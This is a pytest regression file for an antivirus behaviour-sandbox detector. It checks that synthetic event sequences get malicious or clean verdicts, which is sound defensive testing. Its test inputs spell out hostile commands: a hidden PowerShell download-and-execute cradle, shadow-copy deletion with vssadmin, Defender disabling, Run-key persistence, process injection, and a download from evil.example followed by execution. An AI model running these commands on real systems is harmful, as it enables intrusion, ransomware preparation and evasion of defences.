"""HVM 行为沙盒（hvm_behavior）回归测试。

覆盖：
1. token 归一化（文件写入系统目录 / PE 落地 / 进程执行 / 注册表 / 网络 / 注入 / 剪贴板）；
2. 行为特征的**有序阶段匹配**（顺序颠倒不命中）；
3. HVM 检测名、置信度与 verdict 口径（≥0.85 才判 malicious）；
4. rundll32 系统路径不误报 / 非系统路径命中；
5. 剪贴板仅写入加密货币地址才命中；
6. 同源骨架相似度（部分命中给 homology，不改变判定）；
7. 与 Receptor 的集成：`receptor.analyze().to_dict()["hvm"]` 字段存在且在真实样本上命中。
"""
from __future__ import annotations

from pathlib import Path

import pytest

from dreamav.scan import hvm_behavior

SAMPLE_FC25 = Path("data/dataset/val/black") / (
    "fc25cdad1774dff862526db8085fdd42d0b222a563ed9c5cffc8c3abfd27806d.generic-"
    "fc25cdad1774dff862526db8085fdd42d0b222a563ed9c5cffc8c3abfd27806d"
)
SAMPLE_CEE3 = Path("data/dataset/val/black") / (
    "cee3128442b86e3dbc117fe491739c3a21dcd8bd813b2eec8321c59af7537081.pqt-"
    "cee3128442b86e3dbc117fe491739c3a21dcd8bd813b2eec8321c59af7537081"
)


def _file_write(path: str, *, pe: bool = False, api: str = "WriteFile") -> dict:
    return {"type": "file", "api": api, "action": "write", "path": path,
            "detail": f"写入 {path}", "starts_pe": pe}


def _file_copy(src: str, dst: str) -> dict:
    return {"type": "file", "api": "CopyFileA", "action": "copy",
            "detail": f"{src} -> {dst}"}


def _exec(cmdline: str, api: str = "CreateProcessA", action: str = "create") -> dict:
    return {"type": "process", "api": api, "action": action,
            "cmdline": cmdline, "detail": cmdline}


def _shell(detail: str, file: str = "rundll32") -> dict:
    return {"type": "string", "api": "ShellExecuteW", "action": "shell_execute",
            "file": file, "detail": detail}


# ---------------------------------------------------------------- 归一化与匹配

def test_selfcopy_system_dir_then_exec_is_malbehav_c() -> None:
    events = [
        _file_copy(r"C:\Users\analyst\AppData\Local\Temp\x.exe", r"C:\Windows\System32\svch0st.exe"),
        _exec(r"C:\Windows\System32\svch0st.exe"),
    ]
    res = hvm_behavior.analyze(events)
    assert res["ok"] is True
    assert res["verdict"] == "malicious"
    assert res["detection"] == "HVM:Trojan/MalBehav.gen!C"
    assert res["confidence"] >= 0.85
    matched = res["detections"][0]["matched"]
    assert [m["token"] for m in matched] == ["file.copy.system_exec", "proc.exec"]


def test_order_matters_exec_before_write_is_not_matched() -> None:
    events = [
        _exec(r"C:\Windows\System32\svch0st.exe"),
        _file_write(r"C:\Windows\System32\svch0st.exe", pe=True),
    ]
    res = hvm_behavior.analyze(events)
    # 顺序颠倒：copy/write→exec 不成立；但 write→exec 规则也不成立。
    assert res["verdict"] == "clean", res["detections"]


def test_write_pe_then_exec_is_dropper() -> None:
    events = [
        _file_write(r"C:\Users\analyst\AppData\Local\Temp\drop.exe", pe=True),
        _exec(r"C:\Users\analyst\AppData\Local\Temp\drop.exe"),
    ]
    res = hvm_behavior.analyze(events)
    assert res["verdict"] == "malicious"
    assert res["detection"] == "HVM:TrojanDropper/Generic.gen"


def test_stealth_powershell_detected() -> None:
    cmd = (
        'cmd.exe /c powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden '
        '-Command "$ProgressPreference=\'SilentlyContinue\'; IEX (New-Object Net.WebClient).DownloadString(\'http://x/a.ps1\')"'
    )
    res = hvm_behavior.analyze([_exec(cmd, api="CreateProcessA", action="create_process")])
    assert res["verdict"] == "malicious"
    assert res["detection"] == "HVM:TrojanDownloader/PS.gen"


def test_plain_powershell_without_stealth_flags_is_not_detected() -> None:
    res = hvm_behavior.analyze([_exec(r"powershell -NoLogo -Command Get-Date")])
    assert res["verdict"] == "clean"


def test_rundll32_system_path_not_flagged_but_non_system_path_flagged() -> None:
    system = _shell(r'rundll32 "C:\Windows\System32\shell32.dll",Control_RunDLL')
    assert hvm_behavior.analyze([system])["verdict"] == "clean"
    foreign = _shell(r'rundll32 "C:\dreamav\aaaa1111.pqt-aaaa" gfhcgfgDzsRALOPB')
    res = hvm_behavior.analyze([foreign])
    assert res["verdict"] == "malicious"
    assert res["detection"] == "HVM:Trojan/MalBehav.gen!B"


def test_self_delete_cmd_detected() -> None:
    res = hvm_behavior.analyze([_exec(r"C:\Windows\System32\cmd.exe /c  del C:\Windows\Temp\sv0.exe > nul")])
    assert res["detection"] == "HVM:Trojan/MalBehav.gen!S"


def test_clipboard_only_crypto_address_detected() -> None:
    normal = {"type": "clipboard", "api": "SetClipboardData", "action": "set", "detail": "hello world"}
    assert hvm_behavior.analyze([normal])["verdict"] == "clean"
    btc = {"type": "clipboard", "api": "SetClipboardData", "action": "set",
           "detail": "bc1qg73sq2pz05hrcfdxul4kemq5kuew0wtekgzxxp"}
    res = hvm_behavior.analyze([normal, btc])
    assert res["detection"] == "HVM:Trojan/Clipper.gen"
    assert res["verdict"] == "malicious"


def test_remote_inject_requires_write_and_execute() -> None:
    write = {"type": "injection", "api": "WriteProcessMemory", "detail": "写入 1024 字节"}
    execute = {"type": "injection", "api": "CreateRemoteThread", "detail": "创建远程线程"}
    assert hvm_behavior.analyze([write])["verdict"] == "clean"
    res = hvm_behavior.analyze([write, execute])
    assert res["detection"] == "HVM:Trojan/Injector.gen"
    assert res["verdict"] == "malicious"


def test_run_key_then_payload_is_persist_rule() -> None:
    reg = {"type": "registry", "api": "RegSetValueExA", "action": "set",
           "key": r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
           "value": "updater", "detail": "Run"}
    events = [reg, _file_write(r"C:\Users\analyst\AppData\Local\Temp\upd.exe", pe=True)]
    res = hvm_behavior.analyze(events)
    assert res["detection"] == "HVM:Trojan/MalBehav.gen!P"


def test_download_url_then_exec_detected() -> None:
    net = {"type": "network", "api": "WinHttpConnect", "action": "http_request",
           "url": "http://evil.example/p.gif", "detail": "http://evil.example/p.gif"}
    events = [net, _exec(r"C:\Users\analyst\AppData\Local\Temp\a.exe")]
    res = hvm_behavior.analyze(events)
    assert res["detection"] == "HVM:TrojanDownloader/Generic.gen"
    assert res["verdict"] == "malicious"


def test_shadow_delete_and_defender_disable() -> None:
    sh = hvm_behavior.analyze([_exec("vssadmin.exe delete shadows /all /quiet")])
    assert sh["detection"] == "HVM:Ransom/ShadowDelete.gen"
    reg = {"type": "registry", "api": "RegSetValueExA", "action": "set",
           "key": r"HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender",
           "value": "DisableAntiSpyware", "detail": "DisableAntiSpyware"}
    df = hvm_behavior.analyze([reg])
    assert df["detection"] == "HVM:Trojan/DefenseEvasion.gen"


def test_clean_and_empty_events_are_clean() -> None:
    assert hvm_behavior.analyze([])["verdict"] == "clean"
    benign = [
        _file_write(r"C:\Users\analyst\AppData\Local\Temp\out.txt"),
        _exec(r"C:\Program Files\App\app.exe"),
    ]
    res = hvm_behavior.analyze(benign)
    assert res["verdict"] == "clean"
    assert res["detections"] == []


def test_homology_reports_partial_family_match() -> None:
    """部分命中同源骨架：只给 homology 相似度，不误判为 malicious。"""
    events = [_file_copy(r"C:\Users\analyst\AppData\Local\Temp\x.exe", r"C:\Windows\svch0st.exe")]
    res = hvm_behavior.analyze(events)
    assert res["verdict"] == "clean"
    assert res["homology"] is not None
    assert res["homology"]["family"] == "MalBehav"
    assert 0 < res["homology"]["similarity"] < 1


def test_result_is_json_serializable() -> None:
    import json

    res = hvm_behavior.analyze([
        _file_copy(r"C:\Temp\a.exe", r"C:\Windows\b.exe"),
        _exec(r"C:\Windows\b.exe"),
    ])
    json.dumps(res, ensure_ascii=False)


# ---------------------------------------------------------------- Receptor 集成

def test_receptor_result_exposes_hvm_section(monkeypatch) -> None:
    """ReceptorResult 必须带 hvm 字段（空事件时也是 clean 结构）。"""
    from dreamav.scan import receptor

    r = receptor.ReceptorResult()
    r.hvm = hvm_behavior.analyze([])
    d = r.to_dict()
    assert "hvm" in d and d["hvm"]["verdict"] == "clean"


@pytest.mark.skipif(not SAMPLE_FC25.exists(), reason="缺 HVM 真实回归样本")
def test_real_sample_hidden_powershell_is_detected_by_receptor_hvm() -> None:
    from dreamav.scan import receptor

    res = receptor.analyze(SAMPLE_FC25.read_bytes(), budget={"max_seconds": 1.2}, name=SAMPLE_FC25.name)
    assert res.hvm.get("verdict") == "malicious", res.hvm
    assert res.hvm.get("detection", "").startswith("HVM:")


@pytest.mark.skipif(not SAMPLE_CEE3.exists(), reason="缺 HVM 真实回归样本")
def test_real_sample_rundll32_self_exec_is_detected_by_receptor_hvm() -> None:
    from dreamav.scan import receptor

    res = receptor.analyze(SAMPLE_CEE3.read_bytes(), budget={"max_seconds": 1.2}, name=SAMPLE_CEE3.name)
    assert res.hvm.get("verdict") == "malicious", res.hvm
    assert res.hvm.get("detection") == "HVM:Trojan/MalBehav.gen!B"


# ---------------------------------------------------------------- 引擎端到端

def _engine():
    from dreamav.config import load_config
    from dreamav.scan.engine import ScanEngine

    cfg = load_config()
    cfg.set("engines.enabled", None)
    cfg.set("cache.enabled", False)
    cfg.set("knn.enabled", False)
    return ScanEngine(cfg, use_cnn=True, use_yara=True, use_enzyme=True, use_tree=True)


def test_config_hvm_defaults() -> None:
    from dreamav.config import Config

    cfg = Config()
    assert cfg.get("hvm.enabled") is True
    assert cfg.get("hvm.gray_emulate") is True
    assert cfg.get("hvm.raise_verdict") is True
    assert cfg.get("hvm.raise_confidence") == pytest.approx(0.85)


@pytest.mark.skipif(not SAMPLE_FC25.exists(), reason="缺 HVM 真实回归样本")
def test_engine_raises_gray_sample_to_malicious_with_hvm_detection_name() -> None:
    result = _engine().scan_file(SAMPLE_FC25)
    assert result.verdict.value == "malicious", result.reasons
    assert result.detection.startswith("HVM:"), result.detection
    assert any("HVM 行为沙盒命中" in str(r) for r in result.reasons)


@pytest.mark.skipif(not SAMPLE_CEE3.exists(), reason="缺 HVM 真实回归样本")
def test_engine_detection_name_uses_hvm_prefix_for_behavior_raised_sample() -> None:
    result = _engine().scan_file(SAMPLE_CEE3)
    assert result.verdict.value == "malicious", result.reasons
    assert result.detection == "HVM:Trojan/MalBehav.gen!B", result.detection
